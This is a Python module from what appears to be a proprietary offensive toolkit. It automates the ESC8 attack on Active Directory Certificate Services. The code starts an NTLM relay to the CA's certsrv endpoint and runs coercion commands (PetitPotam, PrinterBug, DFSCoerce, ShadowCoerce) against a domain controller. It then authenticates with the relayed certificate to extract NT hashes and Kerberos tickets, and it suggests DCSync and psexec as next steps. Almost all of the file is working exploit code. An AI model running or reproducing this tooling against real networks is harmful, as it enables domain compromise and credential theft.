"""
winxploit.modules.ad.adcs.esc8 - ESC8: NTLM Relay to Web Enrollment
=====================================================================

Exploits **ESC8** -- NTLM relay to AD CS HTTP-based certificate
enrollment endpoints.  When a CA has *Web Enrollment* enabled (the
``certsrv`` IIS application), and NTLM authentication is permitted
without EPA (Extended Protection for Authentication), an attacker can
relay NTLM authentication from a machine account to request a
certificate on behalf of that machine.

**Vulnerability conditions**:

1. The CA has Web Enrollment enabled (``/certsrv/certfnsh.asp``).
2. The web endpoint permits NTLM authentication.
3. EPA (Channel Binding) is not enforced.
4. The attacker can coerce NTLM authentication from a target (e.g.,
   via PetitPotam, PrinterBug, DFSCoerce).

**Attack flow**:

1. Start an NTLM relay server targeting the CA web enrollment endpoint.
2. Coerce NTLM authentication from the target machine (DC, server, etc.)
   using PetitPotam, PrinterBug, or similar coercion technique.
3. The relay server forwards the NTLM auth to the CA and requests a
   certificate for the relayed machine account.
4. Authenticate with the obtained certificate via PKINIT.

**OPSEC Considerations**:

- NTLM relay generates network traffic anomalies.
- Coercion techniques generate RPC calls and SMB traffic.
- Certificate enrollment event on the CA shows the machine account.
- OPSEC rating: HIGH (active network attack).

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.modules.ad.adcs.certipy_wrapper import CertipyWrapper
from winxploit.utils.locale import sanitize_command_arg


class ESC8Module(BaseModule):
    """Exploit ESC8: relay NTLM authentication to AD CS HTTP web
    enrollment to obtain certificates for machine accounts.

    Typical usage::

        use ad/adcs/esc8
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME lowpriv
        set PASSWORD Summer2024!
        set CA_NAME corp-CA
        set CA_HOST ca.corp.local
        set COERCE_TARGET dc01.corp.local
        set LISTENER_IP 10.0.0.50
        set COERCE_METHOD PETITPOTAM
        run
    """

    name = "ad/adcs/esc8"
    description = (
        "ESC8 -- NTLM relay to AD CS HTTP web enrollment endpoint "
        "to obtain machine account certificates"
    )
    authors = [
        "Will Schroeder (Certified Pre-Owned)",
        "Lee Christensen (Certified Pre-Owned)",
        "Lionel Gilles (PetitPotam)",
        "Oliver Lyak (Certipy)",
        "Hackchive Labs",
    ]
    references = [
        "https://posts.specterops.io/certified-pre-owned-d95910965cd2",
        "https://github.com/ly4k/Certipy",
        "https://github.com/topotam/PetitPotam",
        "https://attack.mitre.org/techniques/T1649/",
        "https://attack.mitre.org/techniques/T1557/001/",
    ]
    mitre_attack = ["T1649", "T1557.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "NTLM relay network traffic",
        "RPC coercion calls (PetitPotam, PrinterBug, etc.)",
        "Certificate enrollment event (Event ID 4887) for machine account",
        "SMB/HTTP connections between attacker, target, and CA",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = False

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username (for coercion trigger)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="CA_NAME",
            description="Certificate Authority name",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="CA_HOST",
            description="CA server hostname or IP (web enrollment endpoint)",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="COERCE_TARGET",
            description="Target host to coerce NTLM auth from (e.g. DC)",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="LISTENER_IP",
            description="IP address for the NTLM relay listener",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="LISTENER_PORT",
            description="Port for the NTLM relay listener",
            option_type=OptionType.PORT,
            required=True,
            default=80,
        )
        self.register_option(
            name="COERCE_METHOD",
            description="Authentication coercion method",
            option_type=OptionType.ENUM,
            required=True,
            default="PETITPOTAM",
            choices=["PETITPOTAM", "PRINTERBUG", "DFSCOERCE", "SHADOWCOERCE"],
        )
        self.register_option(
            name="TEMPLATE_NAME",
            description="Template for the relay request",
            option_type=OptionType.STRING,
            required=True,
            default="DomainController",
        )

    async def check(self, session: Any) -> CheckResult:
        """Check if the CA has web enrollment enabled and accessible.

        Also checks for Extended Protection for Authentication (EPA)
        which, when enforced, blocks NTLM relay attacks.  EPA detection
        reduces confidence scoring significantly.
        """
        wrapper = self._build_wrapper()

        try:
            find_result = await wrapper.find(
                session,
                vulnerable=True,
                json_output=True,
                stdout_output=True,
            )

            # Check EPA status on the CA host
            ca_host = self.get_option("CA_HOST")
            epa_status = await self._check_epa(session)

            ca_name = self.get_option("CA_NAME")
            for ca in find_result.cas:
                if ca.ca_name.lower() == ca_name.lower():
                    if any("ESC8" in v.upper() for v in ca.vulnerabilities):
                        # EPA enforcement reduces confidence significantly
                        if epa_status == 2:
                            return CheckResult(
                                vulnerable=False,
                                confidence=0.15,
                                details=(
                                    f"CA '{ca_name}' has web enrollment enabled "
                                    f"but EPA is set to Require (blocks relay)"
                                ),
                            )
                        if epa_status == 1:
                            return CheckResult.likely_vulnerable(
                                confidence=0.55,
                                details=(
                                    f"CA '{ca_name}' has web enrollment with "
                                    f"EPA set to Allow (relay may work)"
                                ),
                            )
                        return CheckResult.likely_vulnerable(
                            confidence=0.90,
                            details=(
                                f"CA '{ca_name}' has web enrollment enabled "
                                f"without EPA (ESC8)"
                            ),
                        )
                    if ca.web_enrollment and ca.web_enrollment.lower() in (
                        "enabled", "true", "yes",
                    ):
                        # Adjust confidence based on EPA status
                        if epa_status == 2:
                            return CheckResult(
                                vulnerable=False,
                                confidence=0.10,
                                details=(
                                    f"CA '{ca_name}' has web enrollment: "
                                    f"{ca.web_enrollment} but EPA=Require blocks relay"
                                ),
                            )
                        confidence = 0.50 if epa_status == 1 else 0.75
                        epa_note = {
                            0: "EPA not enforced",
                            1: "EPA=Allow (may still work)",
                            -1: "EPA status unknown",
                        }.get(epa_status, "EPA status unknown")
                        return CheckResult.likely_vulnerable(
                            confidence=confidence,
                            details=(
                                f"CA '{ca_name}' has web enrollment: "
                                f"{ca.web_enrollment} ({epa_note})"
                            ),
                        )

            # Try direct HTTP probe
            probe_ok = await self._probe_web_enrollment(session, ca_host)
            if probe_ok:
                if epa_status == 2:
                    return CheckResult(
                        vulnerable=False,
                        confidence=0.10,
                        details=(
                            f"Web enrollment accessible at {ca_host} "
                            f"but EPA=Require blocks NTLM relay"
                        ),
                    )
                confidence = 0.55 if epa_status == 1 else 0.80
                return CheckResult.likely_vulnerable(
                    confidence=confidence,
                    details=f"Web enrollment endpoint accessible at {ca_host}",
                )

            return CheckResult.not_vulnerable(
                details="Web enrollment does not appear to be enabled",
            )
        except Exception as exc:
            return CheckResult(
                vulnerable=False, confidence=0.0, details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute ESC8 NTLM relay attack."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        ca_name = self.get_option("CA_NAME")
        ca_host = self.get_option("CA_HOST")
        coerce_target = self.get_option("COERCE_TARGET")
        listener_ip = self.get_option("LISTENER_IP")
        listener_port = self.get_option("LISTENER_PORT")
        coerce_method = self.get_option("COERCE_METHOD")
        template_name = self.get_option("TEMPLATE_NAME")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")

        output_lines.append("=" * 72)
        output_lines.append("  ESC8 -- NTLM Relay to Web Enrollment")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:      {self.get_option('RHOST')}")
        output_lines.append(f"  Domain:         {domain}")
        output_lines.append(f"  CA:             {ca_name}")
        output_lines.append(f"  CA host:        {ca_host}")
        output_lines.append(f"  Coerce target:  {coerce_target}")
        output_lines.append(f"  Listener:       {listener_ip}:{listener_port}")
        output_lines.append(f"  Coerce method:  {coerce_method}")
        output_lines.append(f"  Template:       {template_name}")
        output_lines.append("")

        wrapper = self._build_wrapper()

        try:
            # ------------------------------------------------------------------
            # Step 1: Start NTLM relay
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 1: Starting NTLM relay server ...")
            output_lines.append(
                f"[*]   Target: http://{ca_host}/certsrv/certfnsh.asp"
            )

            relay_ok, relay_out = await wrapper.relay_start(
                session,
                ca=ca_name,
                template=template_name,
                target_ip=ca_host,
                port=listener_port,
            )
            output_lines.append(
                f"[{'+'if relay_ok else '-'}] Relay server: "
                f"{'started' if relay_ok else 'failed to start'}"
            )
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 2: Trigger NTLM coercion
            # ------------------------------------------------------------------
            output_lines.append(f"[*] Step 2: Triggering {coerce_method} coercion ...")
            output_lines.append(f"[*]   Target: {coerce_target}")
            output_lines.append(f"[*]   Callback: {listener_ip}")

            coerce_ok = await self._trigger_coercion(
                session, coerce_method, coerce_target, listener_ip,
                domain, username, password, ntlm_hash,
            )

            if coerce_ok:
                output_lines.append(f"[+] {coerce_method} coercion triggered!")
            else:
                output_lines.append(f"[-] {coerce_method} coercion failed")
                output_lines.append(
                    "[*]   The target may not be vulnerable to this coercion method"
                )
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 3: Check for captured certificate
            # ------------------------------------------------------------------
            output_lines.append(
                "[*] Step 3: Waiting for relayed certificate ..."
            )

            # In a real attack, we'd wait for the relay to complete.
            # Here we check for the resulting PFX file.
            pfx_pattern = f"{coerce_target.split('.')[0]}.pfx"
            output_lines.append(f"[*]   Looking for: {pfx_pattern}")

            # Try to authenticate if we got a certificate
            auth_result = await wrapper.auth(
                session,
                pfx=pfx_pattern,
                domain=domain,
                dc_ip=self.get_option("RHOST"),
            )

            if auth_result.success:
                output_lines.append("[+] Certificate relay successful!")
                artifacts.append(Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=pfx_pattern,
                    action=ArtifactAction.CREATED,
                    description=f"ESC8 relayed certificate for {coerce_target}",
                ))

                if auth_result.nt_hash:
                    output_lines.append(f"[+]   NT hash: {auth_result.nt_hash}")
                    credentials.append(CredentialInfo(
                        cred_type="ntlm_hash",
                        domain=domain,
                        username=auth_result.username or coerce_target,
                        value=auth_result.nt_hash,
                        source=f"ESC8 NTLM relay via {coerce_method}",
                    ))
                if auth_result.ccache_path:
                    output_lines.append(f"[+]   ccache: {auth_result.ccache_path}")
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=auth_result.ccache_path,
                        action=ArtifactAction.CREATED,
                        description="TGT from ESC8 relay",
                    ))
            else:
                output_lines.append(
                    "[-] Certificate relay/authentication did not complete"
                )
                output_lines.append(
                    "[*]   Ensure coercion was successful and the relay captured the auth"
                )

            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ESC8 RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Coerce method:  {coerce_method}")
            output_lines.append(
                f"  Relay success:  {'Yes' if auth_result.success else 'No'}"
            )
            if auth_result.nt_hash:
                output_lines.append(f"  NT hash:        {auth_result.nt_hash}")
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"ESC8 exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "esc_variant": "ESC8",
                "ca_name": ca_name,
                "coerce_target": coerce_target,
                "coerce_method": coerce_method,
                "relay_success": auth_result.success,
                "nt_hash": auth_result.nt_hash,
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1649", "T1557.001"],
            next_recommended=[
                "credential/kerberos/dcsync",
                "lateral/psexec",
                "ad/adcs/esc1",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _check_epa(self, session: Any) -> int:
        """Detect Extended Protection for Authentication (EPA) on the CA.

        EPA (Channel Binding Tokens) blocks NTLM relay attacks when set
        to ``Require``.  This method checks the CA's IIS configuration
        for the ``extendedProtection`` setting via two approaches:

        1. Registry query: ``HKLM\\SYSTEM\\CurrentControlSet\\Services\\
           W3SVC\\Parameters\\ExtendedProtection\\tokenChecking``
        2. IIS ``applicationHost.config`` for ``<extendedProtection>``

        Returns:
            An integer EPA level:

            - ``-1`` -- Could not determine EPA status.
            - ``0``  -- None (vulnerable to relay).
            - ``1``  -- Allow (relay may work in some configurations).
            - ``2``  -- Require (blocks NTLM relay).
        """
        ca_host = self.get_option("CA_HOST")
        safe_ca_host = sanitize_command_arg(ca_host)

        # Approach 1: Query the registry for EPA tokenChecking value
        try:
            reg_cmd = (
                f"reg query "
                f"\"\\\\{safe_ca_host}\\HKLM\\SYSTEM\\CurrentControlSet"
                f"\\Services\\W3SVC\\Parameters\\ExtendedProtection\" "
                f"/v tokenChecking 2>&1"
            )
            result = await session.execute(reg_cmd)
            stdout = result.stdout if hasattr(result, "stdout") else str(result)

            # Parse REG_DWORD value from output
            import re as _re
            match = _re.search(
                r"tokenChecking\s+REG_DWORD\s+0x([0-9a-fA-F]+)", stdout
            )
            if match:
                return int(match.group(1), 16)
        except Exception:
            pass

        # Approach 2: Check IIS config via PowerShell
        try:
            ps_cmd = (
                f"powershell -NoProfile -Command \""
                f"$ep = (Get-WebConfigurationProperty "
                f"-Filter 'system.webServer/security/authentication/"
                f"windowsAuthentication/extendedProtection' "
                f"-Name tokenChecking -PSPath 'IIS:\\Sites\\Default Web Site"
                f"\\CertSrv').Value; Write-Output $ep\""
            )
            result = await session.execute(ps_cmd)
            stdout = result.stdout if hasattr(result, "stdout") else str(result)
            value = stdout.strip().lower()

            epa_map = {
                "none": 0, "0": 0,
                "allow": 1, "1": 1,
                "require": 2, "2": 2,
            }
            if value in epa_map:
                return epa_map[value]
        except Exception:
            pass

        # Approach 3: Try remote IIS applicationHost.config read
        try:
            config_cmd = (
                f"type \"\\\\{safe_ca_host}\\c$\\Windows\\System32"
                f"\\inetsrv\\config\\applicationHost.config\" 2>&1 | "
                f"findstr /i \"extendedProtection tokenChecking\""
            )
            result = await session.execute(config_cmd)
            stdout = result.stdout if hasattr(result, "stdout") else str(result)

            import re as _re
            match = _re.search(
                r"tokenChecking\s*=\s*[\"']?(None|Allow|Require|\d)[\"']?",
                stdout,
                _re.IGNORECASE,
            )
            if match:
                val = match.group(1).lower()
                epa_map = {
                    "none": 0, "0": 0,
                    "allow": 1, "1": 1,
                    "require": 2, "2": 2,
                }
                if val in epa_map:
                    return epa_map[val]
        except Exception:
            pass

        return -1  # Could not determine EPA status

    async def _probe_web_enrollment(
        self, session: Any, ca_host: str,
    ) -> bool:
        """Probe the CA web enrollment endpoint."""
        import shlex

        try:
            safe_host = sanitize_command_arg(ca_host)
            url = f"https://{safe_host}/certsrv/"
            result = await session.execute(
                f"curl -sk -o /dev/null -w '%{{http_code}}' "
                f"{shlex.quote(url)} --connect-timeout 5"
            )
            stdout = result.stdout if hasattr(result, "stdout") else str(result)
            code = stdout.strip().strip("'")
            return code in ("200", "401", "403")
        except Exception:
            return False

    async def _trigger_coercion(
        self,
        session: Any,
        method: str,
        target: str,
        listener: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> bool:
        """Trigger NTLM authentication coercion from the target."""
        import shlex

        # Sanitize all user-provided inputs before shell interpolation
        safe_target = sanitize_command_arg(target)
        safe_listener = sanitize_command_arg(listener)
        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_password = sanitize_command_arg(password or "")

        auth = f"{safe_domain}/{safe_username}"
        if password:
            auth += f":{safe_password}"

        if method == "PETITPOTAM":
            cmd = (
                f"python3 -m petitpotam {shlex.quote(safe_listener)} {shlex.quote(safe_target)} "
                f"-u {shlex.quote(safe_username)} -p {shlex.quote(safe_password)} "
                f"-d {shlex.quote(safe_domain)}"
            )
        elif method == "PRINTERBUG":
            cmd = (
                f"python3 -m printerbug {shlex.quote(auth + '@' + safe_target)} "
                f"{shlex.quote(safe_listener)}"
            )
        elif method == "DFSCOERCE":
            cmd = (
                f"python3 -m dfscoerce -u {shlex.quote(safe_username)} "
                f"-p {shlex.quote(safe_password)} "
                f"-d {shlex.quote(safe_domain)} "
                f"{shlex.quote(safe_listener)} {shlex.quote(safe_target)}"
            )
        elif method == "SHADOWCOERCE":
            cmd = (
                f"python3 -m shadowcoerce -u {shlex.quote(safe_username)} "
                f"-p {shlex.quote(safe_password)} "
                f"-d {shlex.quote(safe_domain)} "
                f"{shlex.quote(safe_listener)} {shlex.quote(safe_target)}"
            )
        else:
            return False

        try:
            result = await session.execute(cmd)
            stdout = result.stdout if hasattr(result, "stdout") else str(result)
            rc = getattr(result, "return_code", -1)
            return rc == 0 or "success" in stdout.lower()
        except Exception:
            return False

    def _build_wrapper(self) -> CertipyWrapper:
        """Construct a CertipyWrapper with input validation."""
        target = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")

        sanitize_command_arg(target)
        sanitize_command_arg(domain)
        sanitize_command_arg(username)
        if password:
            sanitize_command_arg(password)
        if ntlm_hash:
            sanitize_command_arg(ntlm_hash)

        return CertipyWrapper(
            target=target,
            domain=domain,
            username=username,
            password=password,
            ntlm_hash=ntlm_hash,
        )
